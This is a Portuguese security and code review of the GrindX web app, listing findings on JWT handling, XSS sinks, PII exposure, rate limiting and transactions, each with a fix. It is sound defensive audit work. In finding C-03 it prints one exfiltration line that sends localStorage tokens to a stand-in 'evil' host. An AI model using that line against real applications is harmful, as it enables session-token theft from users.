# Revisão Técnica e de Segurança — GrindX

**Data:** 14/12/2026
**Cobertura:** `apps/api-postgres` (auth, DB, schemas, middlewares, uploads), `apps/api-sqlserver` (config/engine), `packages/shared` (security/schemas), `apps/frontend-webapp` (shared, dashboard, 8 módulos, sw.js), infra (nginx, compose, CI)
**Método:** leitura estática de código com verificação pontual nos arquivos; nada foi executado contra banco real.
**Load assumido:** dezenas de usuários internos (LAN), 1 PostgreSQL, 3 containers (compose).

---

## Resumo executivo

O backend é sólido no dia a dia: sem SQL injection, índices coerentes com as queries, `response_model` completo, RBAC e IDOR de mensagens fechados, segredos fora do git. **Mas o subsistema de token tem duas falhas estruturais** (access = refresh sem claim de tipo; logout/troca de senha não revogam nada) **e o frontend tem a cadeia completa de XSS** (JWT em `localStorage` + ~15 sinks de `innerHTML` sem escape, CSP com `unsafe-inline` que não mitiga) para roubá-los. Fora isso: 3 rotas `async def` travando o event loop, PII (CPF/RG/salário) exposta a `operador`, `delete_theme` cross-empresa e rate limit do login spoofável.

**3 críticos, 12 médios, 5 baixos. Plano de correção specado em `docs/superpowers/specs/2026-12-14-hardening-seguranca-design.md` e `docs/superpowers/plans/`.**

---

## Correção de premissa sobre a stack

A stack DB é **100% síncrona**: `create_engine` + `sessionmaker` (`apps/api-postgres/app/database.py:31-38`) com `postgresql+psycopg://` (psycopg3 síncrono). Não existe `AsyncSession` nem `create_async_engine`, logo não há risco de `MissingGreenlet` — o risco real é o inverso: rotas `async def` chamando DB síncrono e bloqueando o event loop (achado M-04).

Confirmado correto no setup DB: `expire_on_commit=False` (`database.py:37`), `pool_pre_ping=True` + `pool_recycle=1800` (`database.py:24-25`), `autoflush=False`, `get_db` com `yield` + `finally: close()`.

---

## 🔴 Críticos

### C-01 — Access token e refresh token são o mesmo JWT (sem claim de tipo)

`apps/api-postgres/app/auth/service.py:371-386` — `_gerar_tokens` assina ambos com payload idêntico (`sub`, `role`, `company_id`), mesma SECRET, mesmo HS256; só o `exp` difere (30 min vs 7 dias).

`service.py:113-133` — `refresh_token()` chama `verificar_jwt` sem distinguir tipo. **Um access token roubado (vale 30 min) pode ser postado em `/v1/auth/refresh` e vira refresh de 7 dias, renovável indefinidamente** (não rotaciona, não valida sessão).

**Correção:** claim `"type": "access" | "refresh"` no payload; `/refresh` rejeita `type != "refresh"`; `get_current_user` rejeita `type != "access"`. Spec: `2026-12-14-hardening-seguranca-design.md`, Task B1.

### C-02 — Logout e troca de senha não revogam nenhum token

`apps/api-postgres/app/auth/router.py:236-251` — logout só fecha o registro de auditoria `Sessao`; o JWT access (30 min) e o refresh (7 dias) continuam válidos. `auth/dependencies.py:24-44` — `get_current_user` valida apenas a assinatura: nunca consulta banco, não checa sessão, `jti` não existe. Troca de senha (`auth/service.py:180-197`) idem.

**Correção:** `jti` no refresh token ligado à `Sessao` (que o login já abre, `auth/router.py:65`); `/refresh` exige sessão aberta com o `jti` atual; logout/troca de senha fecham a sessão → refresh morre. Access expira sozinho em 30 min. Requer migration (coluna `token_jti` em `org.sessoes`). Spec: Task B2.

### C-03 — JWT em `localStorage` + ~15 sinks de `innerHTML` sem escape = cadeia completa de roubo de tokens

**Armazenamento:** `apps/frontend-webapp/shared/app.js:83-94` — `access_token` e `refresh_token` em `localStorage`.

**Sinks (dados da API interpolados sem escape):**

| Arquivo | Linhas | Dado |
|---|---|---|
| `modules/mensagens/script.js` | 65-67, 134, 234 | `nome_completo`/`username` no select de destinatários; `remetente_nome` no card e no thread |
| `modules/users/script.js` | 22, 26 | `nome_completo`, `email` na tabela |
| `modules/admins/script.js` | 19, 23 | idem |
| `dashboard.js` | 247-248, 253-254, 262-263, 273-274, 382-383, 389-390, 398-399, 408-409 | `aba.nome`, `mod.nome`, `mod.url`, `mod.slug`, `mod.icone` |
| `modules/admin-skins/script.js` | 327, 363 | `skin.name`; `template.slug` dentro de `onclick` (quebra de atributo) |
| `modules/structure/script.js` | 168, 181-182, 415, 430, 562-565 | `aba.nome`, `item.nome`, `item.url`, `m.aba_vinculada` |
| `modules/auditoria/script.js` | 14, 33, 146 | `usuario_nome_completo`, `usuario_username`, campos do log |

**Por que a cadeia fecha:** o módulo mensagens TEM `escapeHtml` (`script.js:467-474`) mas não usa nele. `remetente_nome` cru no card executa em todos os destinatários (stored XSS); `email` é editável pelo próprio usuário via `PUT /auth/me` (`modules/profile/script.js:164-179`). O CSP **não mitiga**: `script-src 'unsafe-inline'` (`apps/frontend-webapp/nginx.conf:28`) permite handlers inline (`onerror=`), e não há restrição de navegação — `window.location='http://evil/?t='+localStorage.access_token` exfiltra access + refresh.

**Correção:** `escapeHtml` único compartilhado exposto em `window.grindx.escapeHtml` (via `shared/apiService.js`, que já é requireável e testável em Node) e aplicado nos ~15 sinks. Isso mata a cadeia sem migrar o token para cookie. Migrar para `HttpOnly` cookie fica registrado como evolução futura (ver Backlog). Spec: Tasks F1-F3.

---

## 🟠 Médios

### M-04 — 3 rotas `async def` fazem I/O síncrono no event loop

- `apps/api-postgres/app/mensagens/router.py:225` — `anexar_arquivo`: `db.get` + `service.salvar_anexo_meta` (commit, `mensagens/service.py:450`) dentro de async.
- `apps/api-postgres/app/routers/theme_router.py:497` — `upload_logo`: `db.get` + commit síncrono em async.
- `theme_router.py:421` — `upload_font_or_icon`: `open().write()` síncrono em async.

Todas as demais rotas são `def` (threadpool, correto). **Correção:** `async def` → `def`; `await file.read()` → `file.file.read()`. Task B6.

### M-05 — PII descriptografada exposta a role `operador`

`apps/api-postgres/app/routers/usuario_router.py:27-46` — `GET /v1/usuarios` (role `operador`+) devolve `cpf`, `rg`, `salario`, `endereco`, `telefone` etc. em claro (`schemas/usuario.py:63-89`), apesar de cifrados em repouso (`EncryptedString`, `modules/iam/models/usuario.py:70-98`). O módulo `users` é `role_minima: "operador"` (`seed.py:267`) e o form de edição consome PII direto da listagem (`modules/users/script.js:334-346`). **Correção:** PII sai da resposta comum; novo endpoint admin-only `/v1/usuarios/{id}/completo`; PUT ignora PII de não-admin. Task B3 + F-edição.

### M-06 — `delete_theme` sem filtro de empresa (cross-empresa)

`apps/api-postgres/app/routers/theme_router.py:344-356` chama `service.delete_theme(theme_id)` sem `company_id`, enquanto `update`/`activate`/`get` filtram (`:272-274, 309-311, 327-329`). Admin da empresa A deleta tema da empresa B. **Correção:** passar `company_id` e 404 em mismatch. Task B4.

### M-07 — Rate limit do login spoofável e sem lockout

`apps/api-postgres/app/middleware/rate_limit.py:71-76` — `_get_client_ip` confia cegamente em `X-Forwarded-For` (`core/network.py:16-18`); `POST /v1/auth/token` só tem o limite global (100/60s); storage é `MemoryStorage` por processo. Quem alcança a porta 8002 direto (publicada no compose, `compose.yaml:13`) forja o header e faz brute force ilimitado. **Correção:** limite próprio no login (5/min por IP) + confiar em `X-Forwarded-For` só com `TRUST_PROXY_HEADERS=true`. Task B5.

### M-08 — Caches globais de ORM detached (stale multi-worker + `senha_hash` em cache de processo)

`apps/api-postgres/app/routers/portal_router.py:62-96` (objetos `Aba` com lazy `modulos` em TTLCache → menu stale até 15 min, `invalidate` só afeta o processo local); `repositories/usuario_repository.py:35, 51` (instâncias `Usuario` inteiras, incl. `senha_hash`); `theme_repository.py:30` (idem `CompanyTheme`). Bônus: N+1 no endpoint mais chamado do portal (`build_tree` itera `aba.modulos` lazy por aba). **Correção (backlog):** cachear DTOs/ids, não objetos ORM.

### M-09 — Fluxo de recuperação de senha: 3 falhas encadeadas

`apps/api-postgres/app/auth/service.py:96-105` (senha temporária vira permanente sem flag de troca obrigatória); `service.py:289-291` + `packages/shared/exceptions/base.py:47-58` (`forgot-password` responde 404 distinto → enumeração de username em endpoint público; o login em si é uniforme); `service.py:302-308` + `auth/router.py:148-171` (`temp_password_hash` commitado antes do SMTP → estado órfão válido por 15 min). **Correção (backlog):** resposta única no forgot-password; exigir troca no primeiro login com temp.

### M-10 — ~16 `fetch()` crus com `Authorization` manual, sem refresh nem 401

`modules/admin-skins/script.js:285, 298, 415, 514, 648, 707, 799, 847, 882, 1166, 1225`; `modules/mensagens/script.js:413, 424`; `shared/skinLoader.js:153-158`; `dashboard.js:775-780`. Todos falham silenciosamente em 401 e reimplementam a baseUrl que `shared/config.js` já resolve. **Correção:** estender o `apiService` com `rawBody`/`parse` (FormData/blob) e migrar os 16. Task F4-F5.

### M-11 — Erro 422 do FastAPI vira "[object Object]"

`shared/apiService.js:108` — `detail` do 422 é uma **lista** de objetos; `new Error(lista)` stringifica mal e o usuário nunca vê o campo que falhou. **Correção:** em `parseResponse`, se `detail` for array, mapear `d.msg`. Task F4.

### M-12 — Transações quebradas em dois pontos

`apps/api-postgres/app/services/theme_service.py:237-277` — `_log_history` abre `SessionLocal()` própria (transação separada do write principal) e **engole exceção** (`:273-275`): histórico some em silêncio; em `delete_theme` (`:160-167`) o log "deleted" é commitado **antes** do delete. `routers/portal_router.py:347-356` — `deletar_modulo`: `shutil.rmtree` do frontend roda **antes** do commit; falha de commit deixa módulo órfão sem arquivos. **Correção:** usar a sessão da request; deletar arquivos após commit. Task B7.

### M-13 — Upload de SVG como logo sem sanitização

`apps/api-postgres/app/routers/theme_router.py:507, 526-531` — `image/svg+xml` aceito validando só `content_type`; servido same-origin em `/uploads/` (`main.py:128-129`) com CSP `unsafe-inline` (`middleware/security_headers.py:51`) — SVG navegável executa script na origem da API (impacto menor que C-03: origem 8002 não lê o localStorage do portal). **Correção:** rejeitar SVG para logos (admin usa PNG). Task B8.

### M-14 — Configuração que "vira dev" sem querer + SECRET_KEY default fraca no sqlserver

`apps/api-postgres/app/core/config.py:119-121, 146-159` — `is_production` usa igualdade exata com `"production"`: `ENVIRONMENT=prod`/`staging`/`homolog` herda o CORS dev sem erro. `apps/api-sqlserver/app/core/config.py:42` — default `"your-secret-key-here"` que **não passa pelo validador** (Pydantic não valida defaults). **Correção:** fail-closed (`is_production = environment not in ("development", "dev", "test", "testing")`); SECRET_KEY sem default no sqlserver. Task B8.

### M-15 — `sw.js` cache-first para JS/CSS compartilhados

`apps/frontend-webapp/sw.js:56-61` — os 27 static assets respondem primeiro do cache sem revalidação; deploy sem bump manual de `grindx-v5` serve HTML novo com JS velho. **Correção (backlog):** `stale-while-revalidate`.

---

## 🟡 Baixos

### B-16 — Listener de `document` acumulando a cada re-render do topbar

`dashboard.js:336-342` — `_bindTopbarDropdowns` registra `document.addEventListener('click')` a cada `renderTopbarNav`, sem remover. **Correção:** binding único com guard. Task F6.

### B-17 — Double-submit: botões de salvar sem disable

`modules/users/script.js:105+352`, `admins/script.js:85+323`, `mensagens/script.js:44+339`, `structure/script.js:112-113`, `admin-skins/script.js:43-46` — duplo clique = 2× POST. `profile` e `importer` fazem certo. **Correção:** `btn.disabled = true` + `finally`. Task F6.

### B-18 — JWT sem `iss`/`aud`/`leeway`; bcrypt sem limite de 72 bytes; senha sem política

`packages/shared/security/jwt.py:36-38, 56, 74-76` (HS256 puro, cost 12, timing-safe ok); `packages/shared/schemas/auth.py:20-25`, `schemas/usuario.py:16, 101-103` — senhas >72 bytes truncam silenciosamente no bcrypt; `min_length=6` sem max. **Correção (backlog):** `max_length=72`.

### B-19 — Vazamentos menores de informação

`routers/health_router.py:96-98, 136-139` (503 público inclui `str(exc)` do SQLAlchemy); `middleware/request_id.py:22` (aceita `X-Request-ID` sem sanitizar — log injection); `auth/router.py:75-81` (loga usernames de tentativas falhas); `middleware/security_headers.py:30-32` (HSTS incondicional mesmo em HTTP dev).

### B-20 — Mortos e duplicados no frontend

`shared/core.css` — `app-footer`, `flex-1`, `icon-md`, `theme-option`, `hide-*/show-*`, `grid-lg-4` etc. confirmados sem uso em HTML/JS. `modules/*/style.css` redefinem `btn`/`badge`/`modal*` do core. `showToast` implementado 4× (`dashboard.js:696-709`, `users:275`, `admins:250`, `profile:291`) em vez do `toast` de `shared/components/LoadingSpinner.js:50-64`.

---

## ✅ Verificado e OK

- **SQL Injection:** zero ocorrências exploráveis — `text()` só com constantes ou bind params (`health_router.py:44`; `protheus_router.py:33-36` parametrizado); `order_by` usa enum (`mensagens/service.py:257-260`).
- **Engine/pool:** `pool_pre_ping=True`, `pool_recycle=1800`, `pool_size=10/20` em ambas as APIs; `expire_on_commit=False`; `get_db` yield+close.
- **Schemas:** nenhum router serializa model SQLAlchemy direto; `response_model` completo; `senha_hash`/`temp_password_hash` fora de todos os schemas; `from_attributes=True`.
- **IDOR mensagens/anexos:** fechado (`mensagens/service.py:47-56`; `router.py:286-303` — participante sempre checado).
- **RBAC:** routers admin com `require_role`; escalonamento operador→admin bloqueado (`usuario_router.py:57-100`).
- **401 no fetch:** `apiService.js:136-144` faz refresh single-flight + retry único, sem loop infinito; falha limpa sessão e redireciona.
- **Índices:** username, email (unique), `role/ativo/empresa_id`, `portal_modulos.aba_id`, `company_themes(company_id,is_active)`, partial `ix_mensagens_nao_lidas WHERE lida_em IS NULL` (migrations 001/008/023).
- **Broadcast de mensagens:** transação única, atômico (`mensagens/service.py:103-115`). ContextVar do audit: reset no `finally`, não vaza entre requests.
- **Segredos:** `.env` não versionado (só exemplos); `SECRET_KEY` com validador de entropia no api-postgres; CI usa chave só-de-teste.
- **Tokens em logs/console (frontend):** nenhuma ocorrência.

---

## Backlog (fora do escopo da spec atual)

M-08 (caches de ORM detached), M-09 (fluxo de recuperação), M-15 (sw cache-first), B-18, B-19, B-20 — registrados como próximos passos; ninguém os comissionou ainda. Migração do JWT para cookie `HttpOnly` + CSRF token fica como evolução futura caso o risco interno justifique.

## Não checado

`apps/agente-ia/` inteiro, `alembic/env.py`, `seed.py` completo, `tests/`, `widget/widget.js` inteiro, trechos de `admin-skins/script.js` (linhas 120-270, 420-780, 910-1270), `EncryptedString` em filtros/índices sobre CPF, runtime contra banco real (achados de N+1/stale são inferência de leitura).

## Plano de correção

Spec: `docs/superpowers/specs/2026-12-14-hardening-seguranca-design.md`
Plans: `docs/superpowers/plans/2026-12-14-hardening-seguranca-backend.md` (Tasks B1-B8) e `docs/superpowers/plans/2026-12-14-hardening-seguranca-frontend.md` (Tasks F1-F6)
